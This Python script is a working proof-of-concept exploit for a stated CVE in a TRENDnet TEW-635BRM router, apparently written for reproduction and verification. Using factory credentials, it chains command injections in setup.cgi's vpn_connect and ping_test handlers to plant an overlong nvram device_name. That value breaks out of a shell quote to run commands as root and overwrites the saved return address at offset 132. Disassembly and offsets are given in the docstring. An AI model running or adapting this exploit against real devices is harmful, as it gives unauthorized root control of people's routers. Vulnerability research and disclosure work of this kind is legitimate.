#!/usr/bin/env python3
"""CVE-2026-15480 -- TRENDnet TEW-635BRM 1.00.1C /sbin/rc start_httpd()
stack buffer overflow via nvram `device_name` (CWE-121).

Disassembly (rc 1.00.1C, MIPS BE, base 0x400000):

    start_httpd @ 0x406a44
      addiu sp, sp, -160
      sw    ra, 156(sp)          ; saved ra at sp+156
      ...
      memset(sp+26, 0, 126)
      v1 = *(u16*)(gp-21360)     ; constant 0x22 '"' at sp+24
      strcpy(sp+24, nvram_scm_safe_get("device_name"));   ; 0x406a9c/0x406aa0
      if (http_realm[0]) strcpy(sp+24, http_realm);       ; 0x406ae4
      ...
      sprintf(cmd, "/usr/sbin/mini_httpd -d /usr/www -r \\"%s\\" -c '*.cgi' -t %d&",
              sp+24, 60*timeout)                             ; 0x406b2c
      SYSTEM(cmd)                                            ; 0x406b2c -> system()

  => device_name bytes 0..127 fill sp+24..sp+151 (sp+152 = saved s0),
     bytes 128..131 overwrite saved s0, bytes 132..135 overwrite saved ra.
  => device_name is also spliced inside `-r "..."`, so a `"` closes the quote
     and any following shell text executes as root via SYSTEM() BEFORE the
     function returns and crashes on the overwritten ra.

Trigger: nvram set device_name=<payload>; then `/sbin/rc httpd start`.
Here both steps are reached over HTTP with the factory credentials by using
the CVE-2026-151117 vpn_connect/ping_test injections (needs nvram write; the
advisory notes config-file upload / nvram tampering as the attacker vector).

PAYLOAD (single string, 136 bytes)
    x"; /bin/echo <nonce> >/usr/www/p15480_<nonce>.txt; /bin/echo "<pad>ZZZZ
  - the quote-breakout part executes the echo (writes the nonce in the web
    root; read back over HTTP);
  - the tail places 'ZZZZ' at payload offset 132 -> saved ra = 0x5a5a5a5a;
    on return start_httpd jumps to 0x5a5a5a5a, serial console logs
    `SIGSEGV to rc ... epc = 5a5a5a5a ... ra = 5a5a5a5a` (attacker-controlled
    PC/ra, offset 132; --console-log lets the PoC assert that line too).

EVIDENCE CHANNEL
----------------
* random nonce file read back over HTTP via GET /p15480_<nonce>.txt
  (proves SYSTEM ran the command from the vulnerable buffer as root);
* optional --console-log <file>: assert the kernel SIGSEGV trace of rc with
  epc/ra = 0x5a5a5a5a;
* controls: proof 404 before; benign device_name=TEW-635BRM + rc httpd start
  produces neither the file nor a crash.
Cleanup: device_name is restored to TEW-635BRM (so the web stack keeps a
valid realm) and the proof file is left in the web root (harmless HTML dir).
"""
import argparse
import base64
import subprocess
import http.client
import os
import re
import sys
import time
import urllib.parse

USER, PASS = "admin", "password"
DEFAULT_NAME = "TEW-635BRM"
MARKER = "ZZZZ"            # 0x5a5a5a5a -> saved ra at payload offset 132
RA_OFFSET = 132


def req(host, port, method, path, form=None, timeout=40):
    hdr = "Basic " + base64.b64encode(("%s:%s" % (USER, PASS)).encode()).decode()
    body = urllib.parse.urlencode(form).encode() if form is not None else None
    headers = {"Authorization": hdr}
    if body is not None:
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    try:
        c = http.client.HTTPConnection(host, port, timeout=timeout)
        c.request(method, path, body=body, headers=headers)
        r = c.getresponse()
        data = r.read()
        st = r.status
        c.close()
        return st, data
    except Exception as e:
        return 0, ("<request failed: %s>" % e).encode()


def get(host, port, path, retries=4):
    st, body = 0, b""
    for _ in range(retries):
        st, body = req(host, port, "GET", path)
        if st in (200, 404):
            break
        time.sleep(1)
    return st, body


def setn(host, port, key, value):
    """nvram set via the CVE-2026-151117 vpn_connect relay (cmd_agent_ap,
    root, normal PATH, no length limit)."""
    return req(host, port, "POST", "/setup.cgi", {
        "todo": "vpn_connect", "next_file": "index.htm",
        "policy_name": "x;/usr/sbin/nvram set '%s=%s';" % (key, value)})


def trigger(host, port):
    """/sbin/rc httpd start via the ping_test injection (root, short cmd)."""
    return req(host, port, "POST", "/setup.cgi", {
        "todo": "ping_test", "this_file": "diag.htm", "next_file": "diagping.htm",
        "c4_IPAddr": "127.0.0.1|/sbin/rc httpd start"})


def make_payload(nonce):
    pre = 'x"; /bin/echo %s >/usr/www/p15480_%s.txt; /bin/echo "' % (nonce, nonce)
    pad = "A" * max(0, RA_OFFSET - len(pre))
    payload = pre + pad + MARKER
    assert len(payload) == RA_OFFSET + 4
    return payload


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="http://host:port")
    ap.add_argument("--console-log",
                    help="optional file containing the device serial console "
                         "to assert the rc SIGSEGV")
    ap.add_argument("--console-cmd",
                    help="optional shell command that prints the device serial "
                         "console (e.g. 'docker logs tew635brm'); run before and "
                         "after the trigger and diffed.  Also read from env "
                         "TEW_CONSOLE_CMD when the option is omitted.")
    a = ap.parse_args()
    if not a.console_cmd and not a.console_log:
        a.console_cmd = os.environ.get("TEW_CONSOLE_CMD") or None
    m = re.match(r"^http://([^/:]+):(\d+)$", a.target.rstrip("/"))
    if not m:
        print("bad --target, expected http://host:port")
        print("REPRO_VERDICT: FAIL bad --target")
        return 2
    host, port = m.group(1), int(m.group(2))

    nonce = os.urandom(8).hex()
    proof = "/p15480_%s.txt" % nonce
    payload = make_payload(nonce)
    def read_console():
        if a.console_log:
            try:
                return open(a.console_log, "rb").read().decode("latin1", "replace")
            except Exception as e:
                print("[!] cannot read --console-log %s: %s" % (a.console_log, e))
                return ""
        if a.console_cmd:
            try:
                r = subprocess.run(a.console_cmd, shell=True, capture_output=True,
                                   timeout=20)
                return r.stdout.decode("latin1", "replace")
            except Exception as e:
                print("[!] --console-cmd failed: %s" % e)
                return ""
        return ""

    console_before = read_console() if (a.console_log or a.console_cmd) else ""

    rows = []
    ok = True

    def check(kind, desc, observed, holds):
        nonlocal ok
        rows.append((kind, desc, str(observed)[:80], bool(holds)))
        if not holds:
            ok = False

    # -- setup ----------------------------------------------------------------
    st, body = get(host, port, "/index.htm")
    check("setup", "authenticated GET /index.htm", "HTTP %d, %d bytes" % (st, len(body)),
          st == 200 and len(body) > 300)

    # -- control: proof absent; benign device_name + rc httpd start -----------
    st, _ = get(host, port, proof)
    check("control", "proof file absent before exploit", "HTTP %d" % st, st == 404)

    count_ctl = 0
    for todo, key, val in (("vpn_connect", "device_name", DEFAULT_NAME),):
        setn(host, port, key, val)
        time.sleep(1)
    trigger(host, port)
    time.sleep(2)
    st, _ = get(host, port, proof)
    check("control", "benign device_name + rc httpd start creates no proof file",
          "GET HTTP %d" % st, st == 404)

    # -- exploit: plant 136-byte device_name, trigger start_httpd -------------
    print("[*] device_name payload (%d B): %r" % (len(payload), payload[:96] + "..."))
    st, _ = setn(host, port, "device_name", payload)
    time.sleep(1)
    st2, _ = trigger(host, port)
    check("exploit", "device_name planted and /sbin/rc httpd start triggered",
          "set HTTP %d, trigger HTTP %d" % (st, st2), st2 in (200, 0))

    # nonce readback over HTTP: SYSTEM() ran the quote-broken command as root
    got = b""
    for _ in range(8):
        time.sleep(1)
        gs, got = get(host, port, proof)
        if gs == 200 and got.strip() == nonce.encode():
            break
    check("exploit", "quote-breakout in device_name executed: nonce read back over HTTP",
          "GET HTTP %d %r" % (gs, got[:40]), gs == 200 and got.strip() == nonce.encode())

    # optional: serial console shows controlled ra -> PC control
    if a.console_log or a.console_cmd:
        after = read_console()
        new = after[len(console_before):] if after.startswith(console_before) else after
        hit = re.search(r"SIGSEGV to rc\b.*?epc = 5a5a5a5a.*?ra\s*=\s*5a5a5a5a",
                        new, re.S)
        check("exploit", "serial console: SIGSEGV to rc with epc=ra=0x5a5a5a5a (offset 132)",
              "found" if hit else "not found (%d new console bytes)" % len(new), bool(hit))

    # -- after: web server still answers --------------------------------------
    st, body = get(host, port, "/index.htm")
    check("after", "mini_httpd still serving after rc crash", "HTTP %d" % st, st == 200)

    # -- cleanup: restore default device_name ---------------------------------
    setn(host, port, "device_name", DEFAULT_NAME)
    time.sleep(1)
    trigger(host, port)
    time.sleep(2)
    st, body = get(host, port, "/index.htm")
    check("cleanup", "device_name restored to default; web UI re-launched",
          "GET /index.htm HTTP %d, %d bytes" % (st, len(body)), st == 200)

    print("%-8s %-62s %-82s %s" % ("kind", "check", "observed", "holds?"))
    print("-" * 170)
    for kind, desc, observed, holds in rows:
        print("%-8s %-62s %-82s %s" % (kind, desc[:62], observed, "YES" if holds else "no"))
    print()
    if ok:
        extra = (" + controlled ra=0x5a5a5a5a in serial console"
                 if (a.console_log or a.console_cmd) else "")
        print("REPRO_VERDICT: PASS nvram device_name overflow in /sbin/rc start_httpd: "
              "quote-breakout ran command as root (nonce %s read back over HTTP)%s"
              % (nonce, extra))
        return 0
    print("REPRO_VERDICT: FAIL overflow/command execution not confirmed (see checks above)")
    return 1


if __name__ == "__main__":
    sys.exit(main())
